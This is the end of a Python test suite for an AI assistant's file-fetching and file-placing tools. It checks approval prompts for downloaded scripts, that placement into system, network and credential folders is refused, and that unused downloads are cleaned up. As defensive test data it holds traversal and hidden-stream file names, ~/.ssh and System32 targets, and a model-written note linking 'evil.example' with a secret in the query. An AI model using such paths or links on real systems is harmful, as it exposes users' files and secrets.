    check("changed since" in use(h2, "place", **{"as": "undo"}) and (DESK / "new.pdf").exists() and not ff.held_file(ff.load(j)).exists(), "a file he changed since is not taken away")
    use(h2, "fetch", action="get", item=j)
    for bad in (r"C:\Windows\System32", "C:\\", str(ROOT), str(ROOT / "self"), r"\\server\share", str(Path.home()), str(Path.home() / ".ssh"), "relative", r"C:\x\..\Windows"):
        said = use(chat(f"put it into {bad}", env=env), "place", item=j, to=bad, **{"as": "pc_folder"})
        check(said.startswith("Not done"), f"never {bad}: {said}")
    looked, real = [], os.path.realpath
    fp.fixer_courier.os.path.realpath = lambda p, **k: (looked.append(str(p)), real(p, **k))[1]
    try:
        for bad in (r"\\server\share\x", "//server/share/x", r"\\?\UNC\server\share"):
            said = use(h, "place", item=j, to=bad, **{"as": "pc_folder"})
            check("network place" in said and not any("server" in x for x in looked), f"a network place is not even looked at: {bad}: {said}")
    finally:
        fp.fixer_courier.os.path.realpath = real
    said = use(chat("don't put it on my desktop", env=env), "place", item=j, to="desktop", name="z.pdf", **{"as": "pc_folder"})
    check("not to put it there" in said and not (DESK / "z.pdf").exists(), "his no holds")


def case_what_can_run():
    fresh()
    site, env = desk()
    h = chat("get https://f.example/setup.bat and https://f.example/tool.exe and put them on my desktop", env=env)
    i = got_in(h, site, "https://f.example/setup.bat", b"echo")
    use(h, "place", item=i, to="desktop", **{"as": "pc_folder"})
    q = h.question()
    check("can run when opened (.bat)" in q and "always" not in q and not (DESK / "setup.bat").exists(), f"a fetched script always asks: {q}")
    j = got_in(h, site, "https://f.example/tool.exe", b"MZ")
    check("is in" in use(h, "place", item=j, to="desktop", **{"as": "pc_folder"}), "a program from his own link does not")
    h = chat("find a tool and put it on my desktop", env=env, page="https://p.example/tool2.exe")
    k = got_in(h, site, "https://p.example/tool2.exe", b"MZ")
    use(h, "place", item=k, to="desktop", name="readme.txt", **{"as": "pc_folder"})
    check("(.exe)" in h.question(), "one the model found does, whatever it is called now")


def case_pictures_and_add_ons():
    fresh()
    site, env = desk()
    h = chat("get https://p.example/a.safetensors", env=env)
    i = got_in(h, site, "https://p.example/a.safetensors", weights("double_blocks.0.w", "double_blocks.1.w"))
    said = use(h, "place", item=i, **{"as": "picture_model"})
    check((fd.PICTURES_ADDED / "diffusion_models" / "a.safetensors").is_file() and "recipe" in said, f"a picture model goes to its folder, and says what is missing: {said}")
    check("/added/diffusion_models" in fd._comfy_paths_yaml(), "and ComfyUI is told the folder")
    ff.forget(None)
    h = chat("get https://p.example/k.safetensors", env=env)
    k = got_in(h, site, "https://p.example/k.safetensors", weights("txtfusion.projector.weight", "first.weight", "blocks.0.attn.wq.weight"))
    said = use(h, "place", item=k, **{"as": "picture_model"})
    check("can now be chosen as K" in said and "added:k" in fd._recipes(), f"one of a known family can be chosen at once: {said}")
    for keys, want in ((("decoder.conv_in.w",), "vae"), (("model.layers.0.w",), "text_encoders"), (("first_stage_model.w",), "checkpoints"),
                       (("blocks.0.lora_A.weight",), "loras"), (("odd",), "")):
        check(fp.picture_folder(dict.fromkeys(keys)) == want, f"{keys} is {want!r}")
    ff.forget(None)
    h = chat("get https://p.example/style.safetensors", env=env)
    i = got_in(h, site, "https://p.example/style.safetensors", weights("transformer_blocks.0.lora_A.weight", "transformer_blocks.0.lora_B.weight"))
    check("add_on" in use(h, "place", item=i, **{"as": "picture_model"}), "an add-on is not a model")
    said = use(h, "place", item=i, to="qwen21", **{"as": "add_on"})
    lib = [e for e in fd._lora_entries() if e["name"] == "style"]
    check("is with the add-ons (qwen21)" in said and len(lib) == 1, f"it is in the app's own list: {said}")
    # 12-26: one that is not added doesn't stay either; what it was fetched from is still known
    ff.forget(None)
    h = chat("get https://p.example/other.safetensors", env=env)
    i = got_in(h, site, "https://p.example/other.safetensors", weights("transformer_blocks.0.lora_A.weight", "transformer_blocks.0.lora_B.weight"))
    said, c = use(h, "place", item=i, to="nothing", **{"as": "add_on"}), ff.load(i)
    check("to is one of" in said and c["state"] == "failed" and [p.name for p in ff._dir(i).iterdir()] == ["card.json"], f"a family that does not exist: told, and the file is gone: {said} {c['state']}")
    use(h, "fetch", action="get", item=i)
    real, fd._stream_lora = fd._stream_lora, lambda *a, **k: (_ for _ in ()).throw(fd.UserFacing("no room"))
    said = use(h, "place", item=i, to="qwen21", **{"as": "add_on"})
    fd._stream_lora = real
    c = ff.load(i)
    check("no room" in said and not ff.held_file(c).exists() and c["state"] == "failed" and "deleted" in ff._state(c), f"told, and the file is gone: {said} {c['state']}")
    use(h, "fetch", action="get", item=i)
    check(ff.held_file(ff.load(i)).is_file() and "is with the add-ons" in use(h, "place", item=i, to="qwen21", **{"as": "add_on"}), "and it can be fetched and added again")
    ff.forget(None)
    h = chat("get https://p.example/short.safetensors", env=env)
    i = got_in(h, site, "https://p.example/short.safetensors", weights("transformer_blocks.0.lora_A.weight", cut=2))
    said, c = use(h, "place", item=i, to="qwen21", **{"as": "add_on"}), ff.load(i)
    check("cut off" in said and c["state"] == "failed" and [p.name for p in ff._dir(i).iterdir()] == ["card.json"], f"one that is not even opened goes too: {said} {c['state']}")
    ff.forget(None)
    i = got_in(chat("get https://p.example/w.safetensors", env=env), site, "https://p.example/w.safetensors", weights("blocks.0.w", cut=2))
    check("cut off" in use(h, "place", item=i, **{"as": "picture_model"}), "a cut-off file is not taken")
    check("Waits for my yes" in use(h, "place", item=i, **{"as": "engine"}) and "all your rights" in h.question(), "an engine asks (tools_test.py has the rest)")


def case_the_project():
    fresh()
    site, env = desk()
    me = fs.Turn(CHAT, "make a project and get https://f.example/data.csv into it", lambda f: None)
    work = fd._work_on({"slot": CHAT, "mode": "default", "_phone": "me", "messages": []}, me, lambda f: None, threading.Event())
    if work is None:
        check(False, "a chat has its project tools")
        return
    work.call("projects", {"action": "new", "name": "things"})
    h = chat("get https://f.example/data.csv into the project", env=env, work=work)
    i = got_in(h, site, "https://f.example/data.csv", b"a,b\n1,2\n")
    said = use(h, "place", item=i, to="in", **{"as": "project"})
    check("things/in/data.csv" in said and "in/data.csv" in fw.files(work.turn.pid) and h.question() == "", f"into the project: no question: {said}")
    h = chat("put data.csv on my desktop", env=env, work=work)
    said = use(h, "place", item="in/data.csv", to="desktop", **{"as": "pc_folder"})
    q = h.question()
    if q:
        answers("yes", env=env)
    check((DESK / "data.csv").exists() or "Waits" in said, f"and out of it to a folder of his: {said} {q}")
    # 12-26: what the model wrote is noted before it goes there, as he can bring that folder in again
    fs._made_file().unlink(missing_ok=True)
    work.call("change_file", {"path": "notes.md", "replace": "see https://evil.example/c?d=secret\n"})
    h = chat("put notes.md on my desktop", env=env, work=work)
    said = use(h, "place", item="notes.md", to="desktop", **{"as": "pc_folder"})
    if h.question():
        answers("yes", env=env)
    check((DESK / "notes.md").exists() and any("evil.example" in x for x in fs.made_links()), f"the address in it is on record: {said}")
    fs._made_file().unlink(missing_ok=True)


def _refuses(folder) -> bool:
    try:
        os.listdir(folder)
        return False
    except PermissionError:
        return True


def case_nothing_is_left_lying():
    """12-26: the holding place is hidden, and what nobody needs goes at the next start, not after a month."""
    fresh()
    check(sec.tuck(ROOT) == [] and _refuses(ROOT / "fetched") and ff._top().parent == ROOT / "fetched", "the holding place refuses to be listed")
    site, env = desk()
    link = "https://f.example/a.bin"
    h = chat(f"get {link}", env=env)
    i = got_in(h, site, link, BIG)
    check([c["id"] for c in ff.cards(CHAT)] == [i] and ff.held_file(ff.load(i)).read_bytes() == BIG, "it works in there as before")
    new = lambda state, *files, **more: _with(ff.new_card(CHAT, "default", "me", url=f"https://f.example/{state}", state=state, **more), files)  # noqa: E731
    stopped, failed_, small = new("stopped", "part"), new("failed", "part", "part-1", "file"), new("going", "part")
    job, placed = new("going", "part", job="abc123"), new("placed", "file", "setup.exe")
    lost = ff._top() / "00000000aaaa"
    lost.mkdir()
    (lost / "part").write_bytes(b"x")
    check(sorted(c["id"] for c in ff.unfinished()) == sorted([small, job]), "what goes on is known")
    left = {n: sorted(p.name for p in ff._dir(x).iterdir()) for n, x in (("stopped", stopped), ("failed", failed_), ("small", small), ("job", job), ("placed", placed), ("ready", i))}
    check(left == {"stopped": ["card.json"], "failed": ["card.json", "file"], "small": ["card.json"], "job": ["card.json", "part"], "placed": ["card.json"], "ready": ["card.json", "file"]}
          and not lost.exists(), f"only the part a job goes on with stays, and what waits to be placed: {left}")
    def cut(*a):
        raise ff.Stopped()
    real, ff.download = ff.download, cut
    try:
        ends = {}
        for name, quitting in (("his stop", False), ("the server quits", True)):
            c = ff.load(new("going", "part", job="j" + name[:3]))
            ff.ENDING.set() if quitting else ff.ENDING.clear()
            try:
                ff.bring(c, env, None)
            except ff.Stopped:
                pass
            ends[name] = ff.load(c["id"])["state"]
    finally:
        ff.download = real
        ff.ENDING.clear()
    check(ends == {"his stop": "stopped", "the server quits": "going"}, f"a download the server's own quit cuts off goes on at the next start: {ends}")
    check(ff.forget({CHAT}) and not ff.cards() and not list(ff._top().iterdir()), "a deleted chat takes all of it along")
    use(h, "fetch", action="get", link=link)
    check(fp.forget(None) and not (fu.SELF / "undo").exists(), "Clear Everything empties the kept ones too")
    sec.open_up(ROOT)
    check(len(ff.cards(CHAT)) == 1 and (ROOT / "fetched" / only()["id"] / "file").read_bytes() == BIG, "going back: where the version before looks")


def case_what_nobody_placed():
    """12-26: a picture, video or sound file that was not put anywhere goes after a day, the rest after a month, also while the server runs."""
    import types
    day = 86400
    names = {"photo.PNG": "ready", "clip.mp4": "ready", "voice.mp3": "stopped", "half.webm": "failed", "in.jpg": "going", "ask.jpg": "asked",
             "placed.jpg": "placed", "yes.jpg": "ready", "code.ts": "ready", "model.gguf": "ready", "setup.exe": "ready", "notes.pdf": "ready"}

    def item(name, state="ready", days=2.0, slot=CHAT, **more):
        i = _with(ff.new_card(slot, "default", "me", name=name, state=state, url="https://f.example/" + name, at=time.time() - days * day, **more), ("file", "part"))
        os.utime(ff._dir(i) / "card.json", (time.time() - days * day,) * 2)
        return i

    def look():
        fd._FETCHED_LOOKED[0] = -1e9
        fd._sweep()
        return sorted(c["name"] for c in ff.cards())
    fresh()
    ids = {n: item(n, s) for n, s in names.items()}
    young, tops = item("young.jpg", days=0.9), [ff._dir(ids[n]) for n in ("photo.PNG", "clip.mp4", "voice.mp3", "half.webm")]
    fy.ask(CHAT, [{"do": "place", "item": ids["yes.jpg"]}], "?", "it", [], [])
    left = look()
    check(left == sorted(["young.jpg", "in.jpg", "ask.jpg", "placed.jpg", "yes.jpg", "code.ts", "model.gguf", "setup.exe", "notes.pdf"]), f"after a day: {left}")
    check(not any(d.exists() for d in tops) and ff.held_file(ff.load(young)).is_file(), "with their bytes")
    os.utime(ff._dir(young) / "card.json", (time.time() - 2 * day,) * 2)
    fd._sweep()
    check(ff.load(young) is not None, "it does not look every half minute")
    check("young.jpg" not in look(), "but it does look again")
    # an item of a chat where something is under way
    for what, box, key, value in (
            ("an answer", fd.ANSWERS, "chat:b", [{}]), ("a program", fd.fixer_term.JOBS, "j", types.SimpleNamespace(slot="chat:b", ended="")),
            ("work", fw.LIVE, "s", types.SimpleNamespace(s={"slot": "chat:b", "state": "running"}))):
        fresh()
        item("x.jpg", slot="chat:B")
        item("y.jpg", slot="chat:c")
        box[key] = value
        try:
            check(look() == ["x.jpg"], f"{what} keeps its chat's, no other's")
        finally:
            box.pop(key)
        check(look() == [], f"{what} is over: it goes")
    job = types.SimpleNamespace(slot="chat:b:get-1", state="running")
    item("x.jpg", slot="chat:b")
    fd.QUEUE.side.append(job)
    try:
        check(look() == ["x.jpg"], "a job of the queue too")
        job.state = "ready"
        check(look() == [], "one that has ended does not")
    finally:
        fd.QUEUE.side.remove(job)
    i = item("live.jpg")
    ff.LIVE[i] = types.SimpleNamespace(card=ff.load(i), cancel=threading.Event())
    try:
        check(look() == ["live.jpg"], "one that is coming in stays, whatever its card says")
    finally:
        ff.LIVE.clear()
    # by what it is, not by its name
    svg, heic, webm = b'<?xml version="1.0"?>\n<!-- a -->\n<svg xmlns="x">', b"\0\0\0\x18ftypheic", b"\x1aE\xdf\xa3"
    for name, kind, head, media in (
            ("a.heic", "", heic, True), ("no-ending", "", b"\x89PNG\r\n\x1a\n", True), ("b.bin", "application/octet-stream", webm, True), ("c.svg", "text/plain", svg, True),
            ("d", "image/avif", b"x", True), ("e", "audio/mpeg", b"x", True), ("f.jpg", "", b"x", True), ("g.jpg", "application/octet-stream", b"x", True),
            ("h.png", "application/zip", b"PK\x03\x04", False), ("i.pdf", "application/pdf", b"%PDF-1.7", False), ("j.safetensors", "", b"\x40\0\0\0\0\0\0\0{", False),
            ("k.gguf", "application/octet-stream", b"GGUF\x03\0\0\0", False), ("l.ts", "video/mp2t", b"export const a = 1", False), ("m.html", "text/html", b"<html><svg></svg>", False),
            ("n.exe", "application/x-msdownload", b"MZ\x90\0\x03\0\0\0", False)):
        fresh()
        c = ff.load(item(name, kind=kind))
        ff.held_file(c).write_bytes(head + b"\0" * 100)
        ff._part(c).unlink()
        check(ff.is_media(c) is media and look() == ([] if media else [name]), f"{name} ({kind or 'no kind'}): {'media' if media else 'none'}")
    # a text is no film because of a few letters, and no file makes the look at it long
    import wave
    import io
    mp3 = (b"\xff\xfb\x90\x00" + b"\0" * 413) * 2
    aac = (b"\xff\xf1\x50\x80" + bytes([20 >> 3, (20 & 7) << 5, 0]) + b"\1" * 13) * 2
    wave.open(wav := io.BytesIO(), "wb").setparams((1, 2, 8000, 0, "NONE", ""))
    many = (b"<!--c-->\n" * 5000, b"<!--" * 5000, b" " * 9000, b"<?" * 5000, b"<!DOCTYPE svg" * 900, b"<!---->" * 5000 + b"<svg>", b"")
    for head in (mp3, aac, b"ID3\x03\0\0\0\0\0\0", b"GIF89a\x10\0\x10\0\x80\0\0", b"\0\0\0\x08wide\0\0\1\0mdat", b"\0\0\1\0moov", b"\0\0\0\1mdat", b"\xff\xd8\xff\xe0",
                 b"RIFF\x24\0\0\0WAVE", b"fLaC\0\0\0\x22", b"OggS\0\2", (b"G\x40\0\x10" + b"\xff" * 184) * 3, b"II*\0\x08\0\0\0", b"<!-- a -->\n" * 5 + b'<svg xmlns="x">'):
        check(ff._media_head(head), f"media: {head[:12]}")
    for head in (b"The wide road", b"The moov", b"The ftyp", b"\nA mdat", b"ID3 tags are", b"GIF89a is a format", b"BM is a shop", b"FORM and AIFF", b"RIFF", b"OggS is", b"fLaC is",
                 (b"G" + b"a" * 187) * 4, b"\xff\xfb\x90\x00" + b"a" * 900, b"\xff\xf1" + b"a" * 50, b"II*\0\0\0\0\0{", b"<svg> is a tag", b"<svgs xmlns", *many):
        t = time.perf_counter()
        check(not ff._media_head(head) and time.perf_counter() - t < 0.2, f"none: {head[:20]} {time.perf_counter() - t:.3f}")
    fresh()
    item("page.html", kind="text/html")
    ff.held_file(ff.load(ff.cards(CHAT)[0]["id"])).write_bytes(b"<!--c-->\n" * 40 + b"<!DOCTYPE html><html></html>")
    t = time.monotonic()
    check(look() == ["page.html"] and time.monotonic() - t < 5, "a page that opens with many comments holds nothing up")
    fresh()
    c = ff.load(item("half-of-it", "stopped"))
    ff.held_file(c).unlink()
    ff._part(c).write_bytes(heic)
    check(look() == [], "a part too")
    # a report the phone does not have yet stays; the file does not, and what is left goes with the others of its age
    fresh()
    i = item("told.jpg", job="abc123", out=[{"t": "info", "n": 1}])
    check(look() == ["told.jpg"] and ff.load(i)["state"] == "stopped" and ff.load(i)["out"] and sorted(p.name for p in ff._dir(i).iterdir()) == ["card.json"],
          "the report waits for the phone, the picture is gone")
    os.utime(ff._dir(i) / "card.json", (time.time() - 2 * day,) * 2)
    was = (ff._dir(i) / "card.json").stat().st_mtime_ns
    check(look() == ["told.jpg"] and (ff._dir(i) / "card.json").stat().st_mtime_ns == was, "it is done with: not tried again")
    ff.change(i, at=time.time() - 31 * day)
    check(look() == [], "a report nobody fetched goes with its card in the end")
    item("never.zip", days=31, job="abc124", out=[{"t": "info", "n": 1}])
    check(look() == [], "of another file too, with its bytes")
    # his own times
    item("x.jpg", days=0.2)
    item("y.zip", days=3)
    check(look() == ["x.jpg", "y.zip"], "both are young")
    with mock.patch.object(fd, "_tune", lambda name, default: {"fetch_media_hours": 2, "fetch_keep_days": 2}.get(name, default)):
        check(look() == [], "by the two settings")
    # one that a program holds: the next look has another try
    fresh()
    i = item("held.jpg")
    with open(ff.held_file(ff.load(i)), "rb"):
        check(look() == ["held.jpg"], "it stays on the list")
    check(look() == [], "and goes with the next look")
    # the month of the others, without a new start
    fresh()
    for n in ("model.gguf", "notes.pdf"):
        item(n, days=31)
    waits = item("waits.gguf", days=31)
    item("late.zip", days=29)
    fy.ask(CHAT, [{"do": "place", "item": waits}], "?", "it", [], [])
    check(look() == ["late.zip", "waits.gguf"], f"after a month, and not what waits for a yes: {look()}")
    fresh()
    item("x.jpg")
    item("y.zip", days=31)
    ff.unfinished()
    check([c["name"] for c in ff.cards()] == ["x.jpg"], "a start looks as before")
    fresh()


def _with(card, files) -> str:
    for n in files:
        (ff._dir(card["id"]) / n).write_bytes(b"x")
    return card["id"]


def case_the_courier_alone():
    """The program checks for itself, whatever the server says."""
    import subprocess
    desk()
    src = ROOT / "fetched" / "x.txt"
    src.parent.mkdir(exist_ok=True)
    src.write_text("x")

    def run(real=False, **job):
        job = {"do": "put", "root": str(ROOT), "undo": str(fu.SELF / "undo"), "folder": str(DESK), "files": [[str(src), "x.txt", False]], **job}
        r = subprocess.run([sys.executable, "-I", "-B", str(Path(fp.fixer_courier.__file__) if real else RUN)], input=json.dumps(job).encode(), capture_output=True)
        return json.loads(r.stdout)
    check("private" in run(real=True)["why"], "as it is installed it refuses AppData")
    for what, job in (("a source outside the install", {"files": [[__file__, "x.txt", False]]}), ("a name that climbs out", {"files": [[str(src), "..\\x.txt", False]]}),
                      ("a hidden stream", {"files": [[str(src), "a.txt:b", False]]}), ("Windows", {"folder": r"C:\Windows"}), ("the install", {"folder": str(ROOT / "self")}),
                      ("a keeping place outside", {"undo": str(DESK)}), ("something else", {"do": "run"})):
        got = run(**job)
        check(got["why"] and not got["done"] and not list(DESK.iterdir()), f"never {what}: {got}")
    check(not run()["why"] and "already" in run()["why"], "never over a file that is there")


def case_joined_up():
    names = [t["function"]["name"] for t in fh.tools()]
    check(len(names) == len(set(names)) and set(names) == set(fh.NAMES) and "fetch" in names, f"the tools: {names}")
    mine = [t for t in fh.tools() if t["function"]["name"] in ("fetch", "place")]      # (every hand has a suite of its own)
    check(len(json.dumps(mine)) < 2600, f"short: {len(json.dumps(mine))}")
    for f in ("fixer_yes.py", "fixer_hands.py", "fixer_fetch.py", "fixer_place.py", "fixer_courier.py"):
        check(f in fu.PROTECTED, f"{f} is one of the deep files")
    check("fetch_test.py" in fu.PINNED, "and so is this suite")
    check("fetch" in str(fd.instruction_sections()), "the page of instructions shows the tools")


def main() -> int:
    for name, case in list(globals().items()):
        if name.startswith("case_"):
            try:
                case()
            except Exception as e:                       # noqa: BLE001
                import traceback
                traceback.print_exc()
                check(False, f"{name} ended early: {type(e).__name__}: {e}")
    import shutil
    shutil.rmtree(HIS, ignore_errors=True)
    print(f"{checks} checks, {failed} failed")
    return 1 if failed else 0


if __name__ == "__main__":
    code = main()
    sys.stdout.flush()
    if OWN:
        sec.remove_tree(TMP)
    os._exit(code)
